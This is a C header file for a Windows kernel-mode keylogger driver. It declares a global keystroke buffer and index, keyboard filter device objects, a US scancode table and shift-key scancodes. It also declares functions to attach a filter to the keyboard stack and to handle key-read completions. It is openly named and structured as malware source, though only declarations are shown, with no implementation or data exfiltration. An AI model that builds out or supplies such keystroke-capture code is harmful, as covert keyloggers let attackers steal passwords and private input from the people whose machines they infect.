#ifndef  __KEYLOGGER__H
#define __KEYLOGGER__H


#include "defenitions.h"
#include "Driver.h"

//disable warnings

#pragma warning(disable : 6385)



// macros
#define SCAN_LEFT_SHIFT  0x2A
#define SCAN_RIGHT_SHIFT 0x36



// global variables


extern __declspec(align(8)) CHAR g_KeyLogBuffer[MAX_KEYS_KEYLOGGER];

volatile ULONG g_KeyLogIndex;

extern PDEVICE_OBJECT g_KbdFilterDevice;
extern PDEVICE_OBJECT g_KbdLowerDevice;

extern const CHAR kbd_US[128];

// exported functions 

//NTSTATUS hookKbd();
//static NTSTATUS GetDriverObjectByDeviceName(PUNICODE_STRING DeviceName, PDRIVER_OBJECT* DriverObject);
NTSTATUS AttachKeyboardFilter(PDRIVER_OBJECT DriverObject);
NTSTATUS KbdReadCompletion(PDEVICE_OBJECT DeviceObject, PIRP Irp, PVOID Context);


#endif